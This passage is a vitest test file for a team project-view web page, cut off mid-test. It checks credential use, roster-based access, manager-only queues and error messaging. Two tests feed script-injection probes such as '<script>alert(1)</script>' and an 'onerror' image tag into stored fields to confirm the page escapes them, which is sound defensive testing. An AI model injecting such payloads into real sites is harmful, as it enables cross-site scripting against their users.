/**
 * Where a project stands, for somebody who would rather look than ask.
 *
 * Everything shown here is already in the repository; what is checked is that
 * the page reads it with the right credential, shows only what the person is
 * allowed to see, and keeps the manager's queue to the manager.
 */
import { describe, it, expect, beforeAll, afterAll, beforeEach, vi } from 'vitest';
import http from 'http';
import { JSDOM } from 'jsdom';

const repo = vi.hoisted(() => ({ files: new Map(), prefetchError: null, prefetchErrorCode: null, gone: new Set(), unknown: new Set(), moved: new Map() }));

vi.mock('../src/adapters/github.js', async (orig) => ({
  ...(await orig()),
  listPushableRepos: async () => [],
  listUserOrgs: async () => [],
  repoExistence: async (token, owner, name) => (repo.gone.has(`${owner}/${name}`) ? { state: 'gone' } : repo.unknown.has(`${owner}/${name}`) ? { state: 'unknown' } : { state: 'exists', fullName: repo.moved.get(`${owner}/${name}`) ?? null }),
  GithubSession: class {
    constructor({ owner, repo: name, ghToken }) {
      Object.assign(this, { owner, repo: name, ghToken });
      repo.usedToken = ghToken;
    }

    async prefetch() {
      if (!repo.prefetchError) return;
      const e = new Error(repo.prefetchError);
      if (repo.prefetchErrorCode) e.code = repo.prefetchErrorCode;
      throw e;
    }

    read(p) { return repo.files.has(p) ? { content: repo.files.get(p) } : null; }

    write() {}

    del() {}

    listDir(dir) {
      const prefix = dir.endsWith('/') ? dir : `${dir}/`;
      return [...repo.files.keys()].filter(p => p.startsWith(prefix) && !p.slice(prefix.length).includes('/'))
        .map(p => p.slice(prefix.length)).sort();
    }

    async commit() { return { committed: true }; }
  },
}));

const { kvSet, kvGet, keys, __resetMemory } = await import('../src/oauth/kv.js');
const { readProjectView } = await import('../src/oauth/project-view.js');
// The remembered verdict on a repository, so a test can let it lapse.
const __resetKnown = () => kvSet(keys.repoState('maya@example.com', 'acme', 'old-demo'), null);

let server, base;
beforeAll(async () => {
  process.env.TEAMCTX_BASE_URL = 'https://team.example.app';
  process.env.GITHUB_OAUTH_CLIENT_ID = 'gh-client';
  process.env.GITHUB_OAUTH_CLIENT_SECRET = 'gh-secret';
  process.env.GOOGLE_OAUTH_CLIENT_ID = 'google-client';
  process.env.GOOGLE_OAUTH_CLIENT_SECRET = 'google-secret';
  const { app } = await import('./oauth-server.js');
  server = http.createServer(app).listen(0);
  base = `http://127.0.0.1:${server.address().port}`;
});
afterAll(() => server?.close());

const MANAGER = { id: '7', login: 'maya', name: 'Maya', email: 'maya@example.com', token: 'gho-maya' };
const MEMBER_GOOGLE = { id: null, login: null, name: 'Priya', email: 'priya@example.com', token: null, source: 'google' };

const CONFIG = {
  project: 'Ledger',
  managerKey: 'git:maya@example.com',
  workstreams: [{ id: 'product', number: 1, name: 'Product' }, { id: 'tech', number: 2, name: 'Tech' }],
  roles: [],
  members: [
    { key: 'git:priya@example.com', name: 'Priya', email: 'priya@example.com', workstreams: ['product'] },
    { key: 'git:dev@example.com', name: 'Dev', email: 'dev@example.com' },
    { key: 'agent:a1', name: 'Nightly report', kind: 'agent' },
  ],
};

function project() {
  repo.files = new Map([
    ['.teamctx/config.json', JSON.stringify(CONFIG)],
    ['.teamctx/contributions.jsonl', [
      JSON.stringify({ id: 'c-prod', author: 'Priya', source: 'mcp', text: 'pricing notes', workstream: 'product' }),
      JSON.stringify({ id: 'c-tech', author: 'Dev', source: 'cli', text: 'uptime notes', workstream: 'tech' }),
      JSON.stringify({ id: 'c-loose', author: 'Nobody', source: 'cli', text: 'unreferenced', workstream: null }),
    ].join('\n')],
    ['.teamctx/project.json', JSON.stringify({ name: 'Ledger', records: [{ id: 'p1', type: 'decision', text: 'ship it', status: 'active' }], tasks: [] })],
    ['.teamctx/workstreams/product.json', JSON.stringify({
      id: 'product', name: 'Product',
      records: [{ id: 'w1', type: 'decision', text: 'price it', status: 'active', detail: 'how we price', sourceContributionIds: ['c-prod'] }],
      tasks: [{ id: 'pricing-page', key: '1.1', title: 'Draft the pricing page', owner: 'Priya', status: 'open', sourceContributionIds: ['c-prod'] }],
    })],
    ['.teamctx/workstreams/tech.json', JSON.stringify({
      id: 'tech', name: 'Tech',
      records: [{ id: 't1', type: 'decision', text: 'keep the servers up', status: 'active', sourceContributionIds: ['c-tech'] }],
      tasks: [
        { id: 'migrate-db', key: '2.1', title: 'Migrate the database', owner: 'Dev', status: 'open' },
        { id: 'old-thing', key: '2.2', title: 'Something finished', owner: 'Dev', status: 'done' },
      ],
    })],
    ['.teamctx/queue/c-1.json', JSON.stringify({
      id: 'c-1', number: '1.2', status: 'pending', author: 'Priya', summary: 'adds the pricing tiers', workstream: 'product',
    })],
  ]);
  repo.prefetchError = null;
  repo.prefetchErrorCode = null;
}

/**
 * The page as somebody reads it: not the drawer's on-demand text, the data the
 * assistant buttons use, scripts, styles or icons. "Not on the page" means not
 * here; the drawer shows context only when it is asked to.
 */
const onPage = (html) => html
  .replace(/<aside class="drawer"[\s\S]*?<\/aside>/, '')
  .replace(/<script[\s\S]*?<\/script>/g, '')
  .replace(/<style[\s\S]*?<\/style>/g, '')
  .replace(/<svg[\s\S]*?<\/svg>/g, '');

async function visit(path, user) {
  if (user) await kvSet(keys.session('s'), user);
  const res = await fetch(`${base}${path}`, {
    method: 'GET', redirect: 'manual', headers: user ? { cookie: 'teamctx_sid=s' } : {},
  });
  return { status: res.status, location: decodeURIComponent(res.headers.get('location') || ''), body: await res.text() };
}

const lend = () => kvSet(keys.projectGhCred('acme', 'ledger'), { token: 'gh-lent', lentByEmail: 'maya@example.com' });

function rowPrompt(body, id = 't-pricing-page') {
  return new RegExp(`id="${id}"[^>]*data-prompt="([^"]+)"`).exec(body)[1];
}

beforeEach(() => {
  __resetMemory();
  repo.gone = new Set();
  repo.unknown = new Set();
  repo.moved = new Map();
  project();
});

describe('the manager looking at a project', () => {
  it('sees the parts of the work and who is on each', async () => {
    const { status, body } = await visit('/project/acme/ledger', MANAGER);
    expect(status).toBe(200);
    expect(body).toMatch(/Product[\s\S]*Priya/);
    expect(body).toMatch(/Tech[\s\S]*Dev/);
  });

  it('sees every open task and who has it, and a count of what is done', async () => {
    const { body } = await visit('/project/acme/ledger?tab=tasks', MANAGER);
    expect(body).toContain('Draft the pricing page');
    expect(body).toContain('Migrate the database');
    expect(onPage(body)).not.toContain('Something finished');
    expect(body).toContain('Show history (1 done)');
  });

  it('sees what is waiting on them', async () => {
    const { body } = await visit('/project/acme/ledger?tab=review', MANAGER);
    expect(body).toContain('Waiting on you');
    expect(body).toContain('adds the pricing tiers');
  });

  it('flags a waiting submission whose task was already marked done by hand (#375)', async () => {
    // A submission for a task that is already done still waits for a decision —
    // marking done did not touch the queue — so the page flags it as expected,
    // not stale. The flag has to survive the route's mapping of the queue onto
    // the page, which the template-level test cannot see.
    repo.files.set('.teamctx/queue/c-done.json', JSON.stringify({
      id: 'c-done', number: '2.2', status: 'pending', author: 'Dev',
      forTask: 'old-thing', outputs: [], workstream: 'tech',
    }));
    repo.files.set('.teamctx/queue/c-open.json', JSON.stringify({
      id: 'c-open', number: '2.1', status: 'pending', author: 'Dev',
      forTask: 'migrate-db', outputs: [], workstream: 'tech',
    }));
    const page = onPage((await visit('/project/acme/ledger?tab=review', MANAGER)).body);
    // The done task's submission carries the chip; the open task's does not, so
    // it appears exactly once.
    expect(page).toContain('task already marked done');
    expect(page.match(/task already marked done/g)).toHaveLength(1);
  });

  it('ships the inline output preview wiring to the page (#249)', async () => {
    const { body } = await visit('/project/acme/ledger?tab=tasks', MANAGER);
    // The drawer can render an image inline and a CSV as a bounded table.
    expect(body).toContain('function parseCsvPreview');  // the parser, injected from one source
    expect(body).toContain('opreview-img');              // image preview element + style
    expect(body).toContain('opreview-table');            // CSV table element + style
  });

  it('reads the project with their own GitHub token', async () => {
    await visit('/project/acme/ledger', MANAGER);
    expect(repo.usedToken).toBe('gho-maya');
  });
});

describe('a member looking at the same project', () => {
  it('reads it through the access the project lends', async () => {
    await lend();
    const { status } = await visit('/project/acme/ledger', MEMBER_GOOGLE);
    expect(status).toBe(200);
    expect(repo.usedToken).toBe('gh-lent');
  });

  it('sees only the part of the work they are on', async () => {
    await lend();
    const { body } = await visit('/project/acme/ledger?tab=tasks', MEMBER_GOOGLE);
    expect(body).toContain('Draft the pricing page');
    expect(body).not.toContain('Migrate the database');
    // Scope is the sidebar now: the parts they are on are there to open, and
    // the ones they are not on are not on the page at all.
    expect(body).toContain('>Product<');
    expect(body).not.toContain('>Tech<');
  });

  it('is not shown the approval queue, which is the manager\'s', async () => {
    await lend();
    const { body } = await visit('/project/acme/ledger', MEMBER_GOOGLE);
    expect(body).not.toContain('Waiting on you');
    expect(body).not.toContain('adds the pricing tiers');
  });

  it('is refused on a project whose roster does not name them', async () => {
    await lend();
    const { status, body } = await visit('/project/acme/ledger', { ...MEMBER_GOOGLE, email: 'stranger@example.com' });
    expect(status).toBe(403);
    expect(body).toMatch(/not on the acme\/ledger roster/);
  });

  it('is told plainly when the project lends no access to read it with', async () => {
    const { status, body } = await visit('/project/acme/ledger', MEMBER_GOOGLE);
    expect(status).toBe(403);
    expect(body).toMatch(/has not lent GitHub access/);
  });
});

describe('who counts as the manager', () => {
  it('is nobody, on a project with no gate — the roster still decides', async () => {
    // `canApprove` answers yes to everyone where no gate is pinned. Used here,
    // that let any Google account read any project that lends access.
    repo.files.set('.teamctx/config.json', JSON.stringify({ ...CONFIG, managerKey: undefined, members: [] }));
    await lend();
    const { status, body } = await visit('/project/acme/ledger', { ...MEMBER_GOOGLE, email: 'stranger@example.com' });
    expect(status).toBe(403);
    expect(body).toMatch(/not on the acme\/ledger roster/);
  });

  it('is not somebody who named themselves after a legacy display-name gate', async () => {
    repo.files.set('.teamctx/config.json', JSON.stringify({ ...CONFIG, managerKey: undefined, manager: 'Maya', members: [] }));
    await lend();
    const { status } = await visit('/project/acme/ledger', { ...MEMBER_GOOGLE, name: 'Maya', email: 'stranger@example.com' });
    expect(status).toBe(403);
  });

  it('is the address on the gate, however they signed in', async () => {
    await lend();
    const { body } = await visit('/project/acme/ledger', { ...MEMBER_GOOGLE, email: 'maya@example.com' });
    // Being the manager shows in what the page gives them, not in a line
    // telling them so.
    expect(body).toContain('Waiting on you');
  });
});

describe('what the page does with what the repo says', () => {
  it("escapes a project name, which is somebody else's text", async () => {
    repo.files.set('.teamctx/config.json', JSON.stringify({ ...CONFIG, project: '</title><script>alert(1)</script>' }));
    const { body } = await visit('/project/acme/ledger', MANAGER);
    expect(body).not.toContain('<script>alert(1)</script>');
    expect(body).toContain('&lt;/title&gt;&lt;script&gt;');
  });
});

describe('getting there', () => {
  it('lists the projects somebody is on', async () => {
    await kvSet(keys.connectedProjects('maya@example.com'), { projects: ['acme/ledger'] });
    const { body } = await visit('/projects', MANAGER);
    expect(body).toContain('href="/project/acme/ledger"');
  });

  it('says so when there are none yet', async () => {
    expect((await visit('/projects', MANAGER)).body).toMatch(/Nothing on your list yet/);
  });

  it('leads back to the list from a project', async () => {
    const { body } = await visit('/project/acme/ledger', MANAGER);
    expect(body).toContain('href="/projects">← All projects');
  });

  it('sends a signed-out visitor to sign in, and back again', async () => {
    const r = await visit('/project/acme/ledger');
    expect(r.status).toBe(303);
    expect(r.location).toBe('/signin?returnTo=/project/acme/ledger');
  });

  it('reports a repository it cannot read, rather than failing silently', async () => {
    repo.prefetchError = 'github: repo acme/ledger not found (or PAT lacks access)';
    const { status, body } = await visit('/project/acme/ledger', MANAGER);
    expect(status).toBe(403);
    expect(body).toMatch(/could not be read/);
  });

  it('keeps the person signed in on the error page, not offering "Sign in"', async () => {
    repo.prefetchError = 'github: repo acme/ledger not found (or PAT lacks access)';
    const { body } = await visit('/project/acme/ledger', MANAGER);
    expect(body).toMatch(/Sign out/);
    expect(body).not.toMatch(/href="\/signin"/);
  });

  describe('a GitHub sign-in that cannot see a private repo (a 404) — #342', () => {
    // The adapter marks a repo 404 with this code; the view maps it to plain copy
    // and never shows "PAT" or the raw status on a web page.
    const asRepo404 = () => {
      repo.prefetchError = 'github: repo acme/ledger not found (or PAT lacks access)';
      repo.prefetchErrorCode = 'GITHUB_REPO_404';
    };

    it('never confirms the repo exists, even when the project lends access', async () => {
      // GitHub 404s (not 403s) so a stranger who guesses owner/repo learns
      // nothing. The message must hold that line: a lent credential proves the
      // repo is real, but saying so would confirm it, so the copy stays
      // conditional either way and never claims "shared with your email".
      await lend();
      asRepo404();
      const { status, body } = await visit('/project/acme/ledger', MANAGER);
      expect(status).toBe(403);
      expect(body).toMatch(/If you were invited by email, sign in with Google/);
      expect(body).not.toMatch(/shared with your email/);
      expect(body).not.toContain('PAT');
      expect(body).not.toMatch(/could not be read: github:/);
    });

    it('gives the same conditional copy when the project has lent no access', async () => {
      asRepo404(); // no lend()
      const { status, body } = await visit('/project/acme/ledger', MANAGER);
      expect(status).toBe(403);
      expect(body).toMatch(/If you were invited by email, sign in with Google/);
      expect(body).not.toContain('PAT');
    });

    it('gives a Google sign-in the lent-credential message, not the GitHub-account copy', async () => {
      await lend(); // so a Google sign-in gets as far as reading, then the lent token 404s
      asRepo404();
      const { status, body } = await visit('/project/acme/ledger', MEMBER_GOOGLE);
      expect(status).toBe(403);
      expect(body).toMatch(/the GitHub access its manager lent/);
      expect(body).not.toMatch(/your GitHub account/);
      expect(body).not.toContain('PAT');
    });
  });

  describe('the lapsed-lending banner (#364)', () => {
    // A GitHub-signed member on the roster: reads with their own token, so they
    // never touch (or clear) the lent marker — the right control for "is the
    // banner shown to a non-manager".
    const MEMBER_GH = { id: '9', login: 'dev', name: 'Dev', email: 'dev@example.com', token: 'gho-dev' };

    it('shows the manager that the project\'s GitHub access has lapsed, and names the project', async () => {
      await kvSet(keys.projectLentBroken('acme', 'ledger'), { status: 401, at: 'earlier' });
      const { status, body } = await visit('/project/acme/ledger', MANAGER);
      expect(status).toBe(200);
      expect(onPage(body)).toMatch(/GitHub access for Ledger has lapsed/);
    });

    it('does not show the banner when nothing is recorded', async () => {
      const { body } = await visit('/project/acme/ledger', MANAGER);
      expect(onPage(body)).not.toMatch(/has lapsed/);
    });

    it('never shows the banner to a non-manager, even when the lapse is recorded', async () => {
      await kvSet(keys.projectLentBroken('acme', 'ledger'), { status: 401, at: 'earlier' });
      const { status, body } = await visit('/project/acme/ledger', MEMBER_GH);
      expect(status).toBe(200);
      expect(onPage(body)).not.toMatch(/has lapsed/);
    });
  });

  describe('when GitHub rejects the credential itself', () => {
    const BAD = 'github GET https://api.github.com/repos/acme/ledger → 401: { "message": "Bad credentials" }';

    it('tells a Google member the manager has to lend access again, not GitHub\'s raw error', async () => {
      await lend();
      repo.prefetchError = BAD;
      const { status, body } = await visit('/project/acme/ledger', MEMBER_GOOGLE);
      expect(status).toBe(403);
      expect(body).toMatch(/manager lent, and GitHub no longer accepts it/);
      expect(body).toMatch(/lend the access again/);
      expect(body).not.toMatch(/Bad credentials/);
    });

    it('records the lapse on the project, so the manager is shown it (#364)', async () => {
      await lend();
      repo.prefetchError = BAD;
      await visit('/project/acme/ledger', MEMBER_GOOGLE);
      const marker = await kvGet(keys.projectLentBroken('acme', 'ledger'));
      expect(marker?.status).toBe(401);
    });

    it('clears a recorded lapse once the lent credential reads again (#364)', async () => {
      await lend();
      await kvSet(keys.projectLentBroken('acme', 'ledger'), { status: 401, at: 'earlier' });
      repo.prefetchError = null; // the lent read now goes through
      await visit('/project/acme/ledger', MEMBER_GOOGLE);
      expect(await kvGet(keys.projectLentBroken('acme', 'ledger'))).toBe(null);
    });

    it('sends a GitHub sign-in through sign-in again and back to the page, rather than stopping at an error', async () => {
      repo.prefetchError = BAD;
      await kvSet(keys.session('s'), MANAGER);
      const r = await fetch(`${base}/project/acme/ledger?ws=finance&item=rec-1`, {
        redirect: 'manual', headers: { cookie: 'teamctx_sid=s' },
      });
      expect(r.status).toBe(303);
      expect(decodeURIComponent(r.headers.get('location'))).toBe('/signin?returnTo=/project/acme/ledger?ws=finance&item=rec-1');
      const cookies = r.headers.getSetCookie().join('\n');
      expect(cookies).toMatch(/teamctx_sid=; .*Max-Age=0/);
      expect(cookies).toMatch(/teamctx_retry=1/);
      expect(await kvGet(keys.session('s'))).toBeNull();
    });

    it('does not send somebody round twice: a second refusal inside the minute shows the error', async () => {
      repo.prefetchError = BAD;
      await kvSet(keys.session('s'), MANAGER);
      const r = await fetch(`${base}/project/acme/ledger`, {
        redirect: 'manual', headers: { cookie: 'teamctx_sid=s; teamctx_retry=1' },
      });
      expect(r.status).toBe(403);
      expect(await r.text()).toMatch(/Sign out and sign in again/);
    });

    it('does the same on the contributions page', async () => {
      repo.prefetchError = BAD;
      await kvSet(keys.session('s'), MANAGER);
      const r = await fetch(`${base}/project/acme/ledger/contributions`, {
        redirect: 'manual', headers: { cookie: 'teamctx_sid=s' },
      });
      expect(r.status).toBe(303);
      expect(decodeURIComponent(r.headers.get('location'))).toMatch(/^\/signin\?returnTo=\/project\/acme\/ledger\/contributions/);
    });

    it('does the same on a file download, not a 403 dead-end (#247)', async () => {
      repo.prefetchError = BAD;
      await kvSet(keys.session('s'), MANAGER);
      const r = await fetch(`${base}/project/acme/ledger/task/pricing-page/file/o-f`, {
        redirect: 'manual', headers: { cookie: 'teamctx_sid=s' },
      });
      expect(r.status).toBe(303);
      expect(decodeURIComponent(r.headers.get('location'))).toBe('/signin?returnTo=/project/acme/ledger');
    });

    it('does the same when a file attach meets a stale token, not a 403 (#247)', async () => {
      repo.prefetchError = BAD;
      await kvSet(keys.session('s'), MANAGER);
      const body = '--X\r\nContent-Disposition: form-data; name="file"; filename="a.txt"\r\n'
        + 'Content-Type: text/plain\r\n\r\nhello\r\n--X--\r\n';
      const r = await fetch(`${base}/project/acme/ledger/task/pricing-page/attach`, {
        method: 'POST', redirect: 'manual',
        headers: { cookie: 'teamctx_sid=s', 'content-type': 'multipart/form-data; boundary=X' },
        body,
      });
      expect(r.status).toBe(303);
      expect(decodeURIComponent(r.headers.get('location'))).toBe('/signin?returnTo=/project/acme/ledger');
    });
  });

  describe('a project whose repository was deleted on GitHub', () => {
    const list = async (user = MANAGER) => (await visit('/projects', user)).body;
    const known = (...slugs) => kvSet(keys.connectedProjects('maya@example.com'), { projects: slugs });

    it('is left off the list, and the ones that still exist stay', async () => {
      await known('acme/ledger', 'acme/old-demo', 'acme/other-test');
      repo.gone = new Set(['acme/old-demo', 'acme/other-test']);
      const body = await list();
      expect(body).toContain('acme/ledger');
      expect(body).not.toContain('acme/old-demo');
      expect(body).not.toContain('acme/other-test');
    });

    it('is not removed from what teamctx remembers: it comes back if the repository does', async () => {
      await known('acme/ledger', 'acme/old-demo');
      repo.gone = new Set(['acme/old-demo']);
      expect(await list()).not.toContain('acme/old-demo');
      expect((await kvGet(keys.connectedProjects('maya@example.com'))).projects).toEqual(['acme/ledger', 'acme/old-demo']);
      repo.gone = new Set();
      __resetKnown();
      await known('acme/ledger', 'acme/old-demo');
      expect(await list()).toContain('acme/old-demo');
    });

    it('says there is nothing on the list when every project is gone', async () => {
      await known('acme/old-demo');
      repo.gone = new Set(['acme/old-demo']);
      expect(await list()).toMatch(/Nothing on your list yet/);
    });

    it('is shown under its current name when the repository was renamed or moved, not listed twice', async () => {
      await known('oldorg/ledger', 'acme/ledger');
      repo.moved = new Map([['oldorg/ledger', 'acme/ledger']]);
      const body = await list();
      expect(body).not.toContain('oldorg/ledger');
      expect(body.match(/acme\/ledger/g).length).toBeGreaterThan(0);
      expect(body).toMatch(/href="\/project\/acme\/ledger"/);
    });

    it('stays on the list when GitHub cannot say, which is not the same as gone', async () => {
      await known('acme/ledger', 'acme/flaky');
      repo.unknown = new Set(['acme/flaky']);
      const body = await list();
      expect(body).toContain('acme/ledger');
      expect(body).toContain('acme/flaky');
    });
  });
});

describe('the goal and why it matters, opening the page', () => {
  const setGoal = (goal) => repo.files.set('.teamctx/project.json', JSON.stringify({ name: 'Ledger', goal, records: [], tasks: [] }));
  const block = (body) => /<div class="goal-block" id="goal-block">[\s\S]*?<\/div>/.exec(body)?.[0];

  it('shows the goal, then why it matters, directly under the title', async () => {
    setGoal({ text: 'Open conversations at four health systems', why: 'Buyers ignore cold outreach' });
    const { body } = await visit('/project/acme/ledger', MANAGER);
    const goal = block(body);
    expect(goal).toContain('<p class="goal-text">Open conversations at four health systems</p>');
    expect(goal).toContain('<p class="goal-why">Buyers ignore cold outreach</p>');
    expect(goal.indexOf('goal-text')).toBeLessThan(goal.indexOf('goal-why'));
    expect(body.indexOf('<h1>')).toBeLessThan(body.indexOf('id="goal-block"'));
    expect(body.indexOf('id="goal-block"')).toBeLessThan(body.indexOf('class="layout"'));
  });

  it('shows only the goal when there is no why, with no placeholder', async () => {
    setGoal({ text: 'Open conversations' });
    const goal = block((await visit('/project/acme/ledger', MANAGER)).body);
    expect(goal).toContain('goal-text');
    expect(goal).not.toContain('goal-why');
  });

  it('shows nothing when the project has no goal yet', async () => {
    setGoal(null);
    const { body } = await visit('/project/acme/ledger', MANAGER);
    expect(body).not.toContain('id="goal-block"');
  });

  it('escapes both lines, which are somebody else’s text', async () => {
    setGoal({ text: '<script>alert(1)</script>', why: '<img src=x onerror="alert(2)">' });
    const { body } = await visit('/project/acme/ledger', MANAGER);
    expect(body).not.toContain('<script>alert(1)</script>');
    expect(body).not.toContain('<img src=x onerror');
    expect(block(body)).toContain('&lt;script&gt;');
  });

  it('shows it once, and not as a row in the work', async () => {
    setGoal({ text: 'Reach ten enterprise pilots', why: 'Because' });
    for (const path of ['/project/acme/ledger', '/project/acme/ledger?tab=review']) {
      const { body } = await visit(path, MANAGER);
      expect(onPage(body).match(/Reach ten enterprise pilots/g), path).toHaveLength(1);
    }
  });

  it('is shown to a member too: the goal belongs to the project, not to a part of it', async () => {
    setGoal({ text: 'Reach ten enterprise pilots' });
    await lend();
    const { body } = await visit('/project/acme/ledger', MEMBER_GOOGLE);
    expect(block(body)).toContain('Reach ten enterprise pilots');
  });

  it('shows the goal small and in a regular weight, so it reads as a summary and not a heading', async () => {
    setGoal({ text: 'A goal', why: 'A why' });
    const { body } = await visit('/project/acme/ledger', MANAGER);
    expect(body).toMatch(/\.goal-text\{[^}]*font-size:16px/);
    expect(body).toMatch(/\.goal-text\{[^}]*font-weight:400/);
    // A weight that is not loaded is faked by the browser, which reads as bold.
    expect(body).toMatch(/family=Fraunces:wght@400;500;600/);
  });

  it('cuts a row to a fixed height: tree names two lines, waiting items two, a task one', async () => {
    setGoal({ text: 'A goal', why: 'A why' });
    const { body } = await visit('/project/acme/ledger', MANAGER);
    expect(body).toMatch(/\.node \.nm\{[^}]*-webkit-line-clamp:2/);
    expect(body).toMatch(/\.qmain\{[^}]*-webkit-line-clamp:2/);
    expect(body).toMatch(/\.trow \.ttl\{[^}]*white-space:nowrap[^}]*text-overflow:ellipsis/);
  });

  it('is limited to three lines in all, the goal two at most and the why what is left', async () => {
    const { whyLinesLeft } = await import('../src/views/project.js');
    expect([1, 2, 3, 6].map(whyLinesLeft)).toEqual([2, 1, 1, 1]);
    setGoal({ text: 'A goal', why: 'A why' });
    const { body } = await visit('/project/acme/ledger', MANAGER);
    // The no-JavaScript answer, then the script that does it properly.
    expect(body).toMatch(/\.goal-text\{[^}]*-webkit-line-clamp:2/);
    expect(body).toMatch(/\.goal-why\{[^}]*-webkit-line-clamp:1/);
    expect(body).toContain('var whyLinesLeft = (goalLines) => Math.max(1, 3 - Math.min(2, goalLines))');
    expect(body).toContain('document.fonts.ready.then(fit)');
    expect(body).toContain("window.addEventListener('resize', fit)");
  });

  it('does not cut what is stored: the whole text is in the page, only the display is clamped', async () => {
    const long = 'word '.repeat(300).trim();
    setGoal({ text: long, why: long });
    const { body } = await visit('/project/acme/ledger', MANAGER);
    expect(block(body).split(long).length - 1).toBe(2);
  });
});

describe('what the data function hands back', () => {

  it('gives a member the trees they are on, and no others', async () => {
    await lend();
    const view = await readProjectView({ owner: 'acme', repo: 'ledger', user: MEMBER_GOOGLE });
    expect(Object.keys(view.trees)).toEqual(['product']);
    expect(JSON.stringify(view.trees)).not.toContain('keep the servers up');
  });

  it('keeps a member scoped when the roster knows them by GitHub id', async () => {
    // The gate admits somebody on a key their address has proved, so the scope
    // lookup has to recognise the same key. If only the gate did, the member
    // would be let in and then not found — and a member nobody can find has no
    // scope, meaning every tree in the payload.
    repo.files.set('.teamctx/config.json', JSON.stringify({
      ...CONFIG,
      members: [{ key: 'github:4242', name: 'Priya', workstreams: ['product'] }],
    }));
    await lend();
    await kvSet(keys.githubIdentities('priya@example.com'), { ids: ['4242'] });
    const view = await readProjectView({ owner: 'acme', repo: 'ledger', user: MEMBER_GOOGLE });
    expect(Object.keys(view.trees)).toEqual(['product']);
    expect(JSON.stringify(view.trees)).not.toContain('keep the servers up');
  });

  it('gives the manager all of them', async () => {
    const view = await readProjectView({ owner: 'acme', repo: 'ledger', user: MANAGER });
    expect(Object.keys(view.trees).sort()).toEqual(['product', 'tech']);
  });

  it('always carries the project tree, which everybody inherits', async () => {
    await lend();
    const view = await readProjectView({ owner: 'acme', repo: 'ledger', user: MEMBER_GOOGLE });
    expect(view.projectTree.records[0].text).toBe('ship it');
  });

  it('carries the contributions behind the trees it sent, and no more', async () => {
    await lend();
    const view = await readProjectView({ owner: 'acme', repo: 'ledger', user: MEMBER_GOOGLE });
    expect(Object.keys(view.contributions)).toEqual(['c-prod']);
  });
});

describe('the space above the work', () => {
  it('is a back link and the name, with the repository line gone', async () => {
    const { body } = await visit('/project/acme/ledger', MANAGER);
    const header = body.slice(body.indexOf('class="crumb"'), body.indexOf('class="layout"'));
    expect(header).toContain('All projects');
    expect(header).toContain('Ledger');
    expect(header).not.toContain('class="muted slug"');
    expect(header).not.toContain('acme/ledger');
    // Whether you manage the project is not news to you, and it cost a line
    // that pushed the work below where the eye lands.
    expect(header).not.toMatch(/you manage this project|you are on this project/);
  });

  it('does not tell a member their standing either', async () => {
    await lend();
    const { body } = await visit('/project/acme/ledger', MEMBER_GOOGLE);
    expect(body).not.toContain('you are on this project');
  });
});

/**
 * Settings: the project's plumbing, pinned at the foot of the left column.
 *
 * The one thing in it that matters today is the address an assistant is
 * connected with. It is shown shortened (a person copies it, they do not read
 * it) and the button copies the whole thing.
 */
describe('the Settings block', () => {
  const block = (body) => /<section class="settings"[\s\S]*?<\/section>/.exec(body)?.[0];
  const FULL = 'https://team.example.app/api/mcp/acme/ledger';

  it('holds the connector address, shortened, with the whole address in the tooltip', async () => {
    const { body } = await visit('/project/acme/ledger', MANAGER);
    const settings = block(body);
    expect(settings).toContain('class="section-title">Settings<');
    expect(settings).toMatch(/<span class="mcp-url" id="mcp-url" title="https:\/\/team\.example\.app\/api\/mcp\/acme\/ledger"[^>]*>team\.example\.app\/…\/acme\/ledger<\/span>/);
  });

  it('copies the whole address, never the shortened text', async () => {
    const { body } = await visit('/project/acme/ledger', MANAGER);
    const button = /<button type="button" class="copy-url"[^>]*>/.exec(body)[0];
    expect(button).toContain(`data-url="${FULL}"`);
    expect(button).toContain('aria-label="Copy the MCP URL"');
    expect(body).toContain('Add this as a custom connector in Claude, ChatGPT or Copilot');
    expect(body).toContain('copyText(b.dataset.url)');
  });

  it('is read-only text: no input or textarea carries the address', async () => {
    const { body } = await visit('/project/acme/ledger', MANAGER);
    // The page has task filters (selects), but no field holding the address.
    expect(body).not.toMatch(/<(input|textarea)[^>]*(mcp|api\/mcp)/);
    expect(block(body)).not.toMatch(/<(input|textarea)/);
  });

  it('falls back to the browser copy command where there is no clipboard API', async () => {
    const { body } = await visit('/project/acme/ledger', MANAGER);
    expect(body).toContain('navigator.clipboard && navigator.clipboard.writeText');
    expect(body).toContain("document.execCommand('copy')");
    // The check mark returns to the copy icon after about 1.6 seconds.
    expect(body).toContain("b.classList.add('done')");
    expect(body).toContain('}, 1600);');
  });

  it('is shown to a member too: the address grants nothing, the connector still signs them in', async () => {
    await lend();
    const { body } = await visit('/project/acme/ledger', MEMBER_GOOGLE);
    expect(block(body)).toContain(`data-url="${FULL}"`);
  });

  it('escapes a repository name that needs it', async () => {
    const view = await import('../src/views/project.js');
    const html = view.projectPage({
      user: { name: 'x' },
      view: {
        project: 'P', owner: 'a"b', repo: '<c>', isManager: false, workstreams: [], projectTree: {}, trees: {},
        contributions: {}, tasks: { open: [], done: [] }, pending: null,
      },
      selected: null, origin: 'https://h.test',
    });
    expect(html).not.toContain('<c>');
    expect(html).toContain('/api/mcp/a%22b/%3Cc%3E');
  });

  it('is left out when the page does not know its own address, rather than guessed', async () => {
    const view = await import('../src/views/project.js');
    const html = view.projectPage({
      user: { name: 'x' },
      view: { project: 'P', owner: 'a', repo: 'b', isManager: false, workstreams: [], projectTree: {}, trees: {}, contributions: {}, tasks: { open: [], done: [] }, pending: null },
      selected: null, origin: null,
    });
    expect(html).not.toContain('class="settings"');
  });

  it('sits at the foot of a pinned left column, after the work and inside the same column', async () => {
    const { body } = await visit('/project/acme/ledger', MANAGER);
    const rail = /<aside>\s*<div class="rail-work">[\s\S]*?<section class="settings"[\s\S]*?<\/aside>/.exec(body)?.[0];
    expect(rail).toBeTruthy();
    expect(rail.indexOf('The work')).toBeLessThan(rail.indexOf('class="settings"'));
    expect(body).toMatch(/\.layout>aside\{position:sticky;top:12px;display:flex;flex-direction:column;[^}]*max-height:calc\(100vh - 24px\)\}/);
    expect(body).toMatch(/\.rail-work\{[^}]*overflow-y:auto/);
    expect(body).toMatch(/\.settings\{flex:none/);
  });

  it('is fitted to the screen on scroll, resize and when fonts load, with 260px as the least', async () => {
    const { body } = await visit('/project/acme/ledger', MANAGER);
    expect(body).toContain("window.addEventListener('scroll', fitRail");
    expect(body).toContain("window.addEventListener('resize', fitRail)");
    expect(body).toContain('document.fonts.ready.then(fitRail)');
    expect(body).toContain('Math.max(260, window.innerHeight - top - 12)');
  });

  it('is an ordinary section after the work under 900px: one column, no pinning', async () => {
